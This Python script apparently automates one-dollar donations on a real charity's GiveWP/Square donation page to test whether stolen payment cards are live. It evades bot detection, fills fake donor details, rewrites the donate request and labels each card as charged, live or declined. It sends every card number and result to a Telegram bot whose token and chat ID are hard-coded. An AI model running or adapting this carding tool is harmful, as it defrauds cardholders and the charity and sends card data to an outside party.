#!/usr/bin/env python3
# ============================================================
#  sq_fast.py — v2 — force-click + fast-fill + bail-fast
# ============================================================

import re, time, json, sys, asyncio
import httpx
from playwright.async_api import async_playwright

TG_BOT_TOKEN = "7327856614:AAG9fY6rjp_wPKTLNnQCgoZdzagla3h9-80"
TG_CHAT_ID = "6843321125"

SQUARE_URL = "https://www.andrewscenter.com/donate/"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36")


def log(msg):
    print(f"[SQ] {msg}", flush=True)


async def tg(text):
    try:
        async with httpx.AsyncClient(timeout=30) as c:
            await c.post(
                f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendMessage",
                data={"chat_id": TG_CHAT_ID, "text": text[:4000]},
            )
    except Exception:
        pass


async def _wait_frame(page, url_part, timeout_s, poll_ms=150):
    deadline = time.time() + timeout_s
    while time.time() < deadline:
        for f in page.frames:
            if url_part in (f.url or ""):
                return f
        await page.wait_for_timeout(poll_ms)
    return None


async def _wait_child_frame(frame, name_part, timeout_s, poll_ms=150):
    deadline = time.time() + timeout_s
    np = name_part.lower()
    while time.time() < deadline:
        for f in frame.child_frames:
            n = ((f.name or "") + " " + (f.url or "")).lower()
            if np in n:
                return f
        await frame.wait_for_timeout(poll_ms)
    return None


async def _fill_fast(frame, selector, value):
    """Set input value via native setter + dispatch events — no stability wait."""
    try:
        return await frame.evaluate("""([sel, val]) => {
            const el = document.querySelector(sel);
            if (!el) return false;
            try {
                const desc = Object.getOwnPropertyDescriptor(
                    window.HTMLInputElement.prototype, 'value'
                );
                if (desc && desc.set) desc.set.call(el, val);
                else el.value = val;
            } catch(e) { el.value = val; }
            el.dispatchEvent(new Event('input', {bubbles: true}));
            el.dispatchEvent(new Event('change', {bubbles: true}));
            el.dispatchEvent(new Event('blur', {bubbles: true}));
            return true;
        }""", [selector, value])
    except Exception:
        return False


async def _click_fast(locator, timeout=3000):
    """Click with force=True — skip stability wait."""
    try:
        if await locator.count() == 0:
            return False
        await locator.click(timeout=timeout, force=True)
        return True
    except Exception:
        return False


STEP2_COND = """() => {
    const steps = document.querySelectorAll('.givewp-donation-form__step');
    for (const s of steps) {
        if (s.className.includes('--visible') && !s.className.includes('--start')) {
            if (s.querySelector('input[name="firstName"]')) return true;
        }
    }
    return false;
}"""

STEP3_COND = """() => {
    const steps = document.querySelectorAll('.givewp-donation-form__step');
    for (const s of steps) {
        if (s.className.includes('--visible')) {
            if (s.querySelector('input[name="address1"]')) return true;
        }
    }
    return false;
}"""


async def check_square_fast(card_full, debug=False, target_url=SQUARE_URL, tg_updates=True):
    t_start = time.time()
    timings = {}
    result = {"ok": False, "status": "ERROR", "message": "",
              "card": card_full, "elapsed": 0.0, "timings": timings}

    parts = card_full.replace("/", "|").split("|")
    if len(parts) < 4:
        result["message"] = "invalid card format"
        result["elapsed"] = round(time.time() - t_start, 2)
        return result
    cn, em, ey, cv = (p.strip() for p in parts[:4])
    exp_str = f"{int(em):02d}/{str(ey)[-2:]}"

    first_name, last_name, email = "Brop", "Wafa", "wafabro657@gmail.com"
    address1, address2 = "W23 W 236th Ave", "Kensington Gardens"
    city, state, zip_code = "Schneider", "CA", "90011"
    amount = "1"

    async def _t(label, t0, extra=""):
        dt = round(time.time() - t0, 2)
        timings[label] = dt
        line = f"⏱ {label}: {dt}s {extra}".strip()
        log(line)
        if tg_updates:
            await tg(line)

    if tg_updates:
        await tg(f"🚀 square check start\ncard: {card_full}")

    async with async_playwright() as pw:
        browser = await pw.chromium.launch(
            headless=True,
            args=["--no-sandbox", "--disable-setuid-sandbox",
                  "--disable-dev-shm-usage", "--disable-gpu",
                  "--disable-blink-features=AutomationControlled",
                  "--window-size=540,1170"],
        )
        try:
            ctx = await browser.new_context(
                user_agent=UA, viewport={"width": 540, "height": 1170},
                locale="en-US", timezone_id="America/New_York",
                device_scale_factor=2, is_mobile=True, has_touch=True,
                ignore_https_errors=True,
            )
            await ctx.add_init_script("""
                Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
                Object.defineProperty(navigator, 'plugins', {get: () => [1,2,3,4,5]});
                Object.defineProperty(navigator, 'languages', {get: () => ['en-US','en']});
            """)
            page = await ctx.new_page()

            captured = {"nonce": None}
            response_data = {"checkout_response": None}

            async def on_request(req):
                if "pci-connect.squareup.com" in req.url and "card-nonce" in req.url:
                    try:
                        post = req.post_data
                        if post:
                            m = re.search(r'"(cnon:[^"]+)"', post)
                            if m: captured["nonce"] = m.group(1)
                    except Exception: pass

            async def on_response(resp):
                try:
                    if "givewp-route=donate" in resp.url:
                        response_data["checkout_response"] = await resp.text()
                except Exception: pass

            async def intercept_donate(route):
                request = route.request
                if "givewp-route=donate" in request.url and request.method == "POST":
                    pd = request.post_data or ""
                    mod = re.sub(r'(name="donationType"\r\n\r\n)[^\r\n]+', r'\1single', pd)
                    mod = re.sub(r'(name="subscriptionPeriod"\r\n\r\n)[^\r\n]+', r'\1one-time', mod)
                    mod = re.sub(r'(name="subscriptionFrequency"\r\n\r\n)[^\r\n]+', r'\g<1>1', mod)
                    mod = re.sub(r'(name="subscriptionInstallments"\r\n\r\n)[^\r\n]+', r'\g<1>0', mod)
                    await route.continue_(post_data=mod if mod != pd else pd)
                else:
                    await route.continue_()

            page.on("request", on_request)
            page.on("response", on_response)
            await ctx.route("**/*givewp-route=donate*", intercept_donate)

            # goto
            t0 = time.time()
            await page.goto(target_url, wait_until="domcontentloaded", timeout=45_000)
            await _t("goto", t0)

            # iframe
            t0 = time.time()
            give_frame = await _wait_frame(page, "givewp-route=donation-form-view", 10)
            if not give_frame:
                await page.reload(wait_until="domcontentloaded", timeout=45_000)
                give_frame = await _wait_frame(page, "givewp-route=donation-form-view", 12)
            await _t("iframe", t0)
            if not give_frame:
                result["message"] = "GiveWP iframe not found"
                result["elapsed"] = round(time.time() - t_start, 2)
                if tg_updates: await tg("❌ iframe not found")
                return result

            # one-time
            t0 = time.time()
            for sel in ['button:has-text("One Time")', 'label:has-text("One Time")',
                        'div[role="radio"]:has-text("One Time")', 'span:has-text("One Time")']:
                try:
                    loc = give_frame.locator(sel).first
                    if await loc.count() > 0:
                        await _click_fast(loc, 2000)
                        break
                except Exception: continue
            await _t("one_time", t0)

            # amount
            t0 = time.time()
            for sel in ['input#amount-custom', 'input[placeholder*="amount" i]']:
                if await _fill_fast(give_frame, sel, amount):
                    break
            await _t("amount", t0)

            # donate click — force + verify step2
            t0 = time.time()
            donate_clicked = False
            for sel in ['button[type="submit"]:has-text("Donate now")',
                        'button:has-text("Donate now")']:
                try:
                    btn = give_frame.locator(sel).first
                    if await btn.count() > 0:
                        if await _click_fast(btn, 3000):
                            donate_clicked = True
                            log(f"donate clicked via {sel}")
                            break
                except Exception: continue
            await _t("donate_click", t0, extra=f"(ok={donate_clicked})")
            if not donate_clicked:
                result["message"] = "donate click failed"
                result["elapsed"] = round(time.time() - t_start, 2)
                if tg_updates: await tg("❌ donate click failed")
                return result

            # step2 wait
            t0 = time.time()
            step2_ok = False
            try:
                await give_frame.wait_for_function(STEP2_COND, timeout=15_000, polling=150)
                step2_ok = True
            except Exception:
                pass
            await _t("step2_wait", t0, extra=f"(ok={step2_ok})")
            if not step2_ok:
                result["message"] = "step2 not reached (donate click may have failed)"
                result["elapsed"] = round(time.time() - t_start, 2)
                if tg_updates: await tg("❌ step2 not reached — bailing")
                return result

            # name/email — fast fill
            t0 = time.time()
            for sel, val in [('input[name="firstName"]', first_name),
                             ('input[name="lastName"]', last_name),
                             ('input[name="email"]', email)]:
                await _fill_fast(give_frame, sel, val)
            await _t("name_fill", t0)

            # continue click
            t0 = time.time()
            cont_clicked = False
            for sel in ['button[type="submit"]:has-text("Continue")',
                        'button:has-text("Continue")']:
                try:
                    btn = give_frame.locator(sel).first
                    if await btn.count() > 0:
                        if await _click_fast(btn, 3000):
                            cont_clicked = True
                            break
                except Exception: continue
            await _t("continue_click", t0, extra=f"(ok={cont_clicked})")
            if not cont_clicked:
                result["message"] = "continue click failed"
                result["elapsed"] = round(time.time() - t_start, 2)
                if tg_updates: await tg("❌ continue click failed")
                return result

            # step3 wait
            t0 = time.time()
            step3_ok = False
            try:
                await give_frame.wait_for_function(STEP3_COND, timeout=15_000, polling=150)
                step3_ok = True
            except Exception:
                pass
            await _t("step3_wait", t0, extra=f"(ok={step3_ok})")
            if not step3_ok:
                result["message"] = "step3 not reached"
                result["elapsed"] = round(time.time() - t_start, 2)
                if tg_updates: await tg("❌ step3 not reached — bailing")
                return result

            # address
            t0 = time.time()
            try:
                await give_frame.evaluate("""() => {
                    const s = document.querySelector('select[name="country"]');
                    if (s) { s.value = 'US'; s.dispatchEvent(new Event('change', {bubbles: true})); }
                }""")
            except Exception: pass
            try:
                await give_frame.wait_for_function("""() => {
                    const s = document.querySelector('select[name="state"]');
                    return s && s.options && s.options.length > 2;
                }""", timeout=4000, polling=150)
            except Exception: pass
            for sel, val in [('input[name="address1"]', address1),
                             ('input[name="address2"]', address2),
                             ('input[name="city"]', city),
                             ('input[name="zip"]', zip_code)]:
                await _fill_fast(give_frame, sel, val)
            try:
                await give_frame.evaluate(f"""() => {{
                    const s = document.querySelector('select[name="state"]');
                    if (s) {{ s.value = '{state}'; s.dispatchEvent(new Event('change', {{bubbles: true}})); }}
                }}""")
            except Exception: pass
            try:
                await give_frame.evaluate("""() => {
                    const cb = document.querySelector('input#square');
                    if (cb) { cb.click(); }
                }""")
            except Exception: pass
            await _t("address_fill", t0)

            # card iframe
            t0 = time.time()
            card_frame = await _wait_child_frame(give_frame, "single-card", 10, poll_ms=150)
            await _t("card_iframe", t0)
            if not card_frame:
                result["message"] = "card iframe not found"
                result["elapsed"] = round(time.time() - t_start, 2)
                if tg_updates: await tg("❌ card iframe not found")
                return result

            # card fill — focus via evaluate, type via keyboard
            t0 = time.time()

            async def _focus_and_type(selector, value, delay=30):
                try:
                    focused = await card_frame.evaluate("""(sel) => {
                        const el = document.querySelector(sel);
                        if (!el) return false;
                        el.focus(); el.click();
                        return true;
                    }""", selector)
                    if not focused:
                        return False
                    await page.keyboard.press("Control+A")
                    await page.keyboard.press("Delete")
                    await page.keyboard.type(value, delay=delay)
                    await page.keyboard.press("Tab")
                    return True
                except Exception:
                    return False

            await _focus_and_type('#cardNumber', cn)
            await _focus_and_type('#expirationDate', exp_str)
            await _focus_and_type('#cvv', cv)
            await _focus_and_type('#postalCode', zip_code)
            await _t("card_type", t0)

            # nonce wait
            t0 = time.time()
            nonce_ok = False
            try:
                await give_frame.wait_for_function("""() => {
                    for (const inp of document.querySelectorAll('input')) {
                        if (inp.name && inp.name.includes('square-card-nonce') && inp.value) return true;
                    }
                    return false;
                }""", timeout=20_000, polling=150)
                nonce_ok = True
                val = await give_frame.evaluate("""() => {
                    for (const inp of document.querySelectorAll('input')) {
                        if (inp.name && inp.name.includes('square-card-nonce') && inp.value) return inp.value;
                    }
                    return null;
                }""")
                if val: captured["nonce"] = val
            except Exception:
                pass
            await _t("nonce_wait", t0, extra=f"(ok={nonce_ok})")

            # submit
            t0 = time.time()
            submitted = False
            for sel in ['button[type="submit"]:has-text("Donate now")',
                        'button:has-text("Donate now")', 'button[type="submit"]']:
                try:
                    btn = give_frame.locator(sel).first
                    if await btn.count() > 0:
                        if await _click_fast(btn, 3000):
                            submitted = True
                            break
                except Exception: continue
            await _t("submit", t0, extra=f"(ok={submitted})")
            if not submitted:
                result["message"] = "submit button not found"
                result["elapsed"] = round(time.time() - t_start, 2)
                if tg_updates: await tg("❌ submit failed")
                return result

            # response
            t0 = time.time()
            deadline = time.time() + 60
            while time.time() < deadline:
                if response_data["checkout_response"]:
                    break
                await asyncio.sleep(0.2)
            await _t("response_wait", t0,
                     extra=f"(got={'yes' if response_data['checkout_response'] else 'no'})")

            # parse
            if response_data["checkout_response"]:
                try:
                    j = json.loads(response_data["checkout_response"])
                    if j.get("type") == "redirect":
                        rurl = str(j.get("data", {}).get("redirectUrl", ""))
                        if "confirmation-receipt" in rurl:
                            rid = rurl.split("receipt-id=")[-1][:16] if "receipt-id=" in rurl else ""
                            result.update({"ok": True, "status": "CHARGE",
                                           "message": f"CHARGE 1.00$ (receipt: {rid})",
                                           "redirect_url": rurl})
                        else:
                            result.update({"ok": False, "status": "DECLINED",
                                           "message": f"redirect: {rurl[:100]}"})
                    else:
                        data = j.get("data", {})
                        errs = data.get("errors", {})
                        err_inner = errs.get("errors", {})
                        if err_inner:
                            for code, msgs in err_inner.items():
                                msg = msgs[0] if isinstance(msgs, list) and msgs else str(msgs)
                                im = re.search(r"'([A-Z_]+)'", msg)
                                ic = im.group(1) if im else code
                                ic_up = str(ic).upper()
                                msg_up = str(msg).upper()
                                if "INSUFFICIENT" in ic_up or "INSUFFICIENT_FUNDS" in msg_up:
                                    result.update({"ok": True, "status": "LIVE",
                                                   "message": "INSUFFICIENT_FUNDS",
                                                   "error_code": ic, "detail": msg})
                                else:
                                    result.update({"ok": False, "status": "DECLINED",
                                                   "message": ic, "error_code": ic, "detail": msg})
                                break
                        else:
                            result.update({"ok": False, "status": "DECLINED",
                                           "message": str(data)[:200] or "unknown"})
                except Exception as e:
                    result.update({"ok": False, "status": "DECLINED",
                                   "message": f"parse error: {e}"})
            else:
                result.update({"ok": False, "status": "DECLINED",
                               "message": "no response captured"})

            result["elapsed"] = round(time.time() - t_start, 2)
            if tg_updates:
                emoji = {"CHARGE": "🔥", "LIVE": "💵", "DECLINED": "❌"}.get(result["status"], "?")
                await tg(f"{emoji} square result\ncard: {card_full}\nstatus: {result['status']}\nmsg: {result['message']}\ntotal: {result['elapsed']}s")
            return result
        finally:
            try: await browser.close()
            except Exception: pass


async def main():
    card = sys.argv[1] if len(sys.argv) > 1 else "5449280103025025|09|2029|376"
    res = await check_square_fast(card, debug=True, tg_updates=True)
    print(f"\n[RESULT] {res['status']} | {res['message']} | {res['elapsed']}s", flush=True)
    print("[TIMINGS]:", flush=True)
    for k, v in sorted(res["timings"].items(), key=lambda x: -x[1]):
        print(f"   {k}: {v}s", flush=True)


if __name__ == "__main__":
    asyncio.run(main())
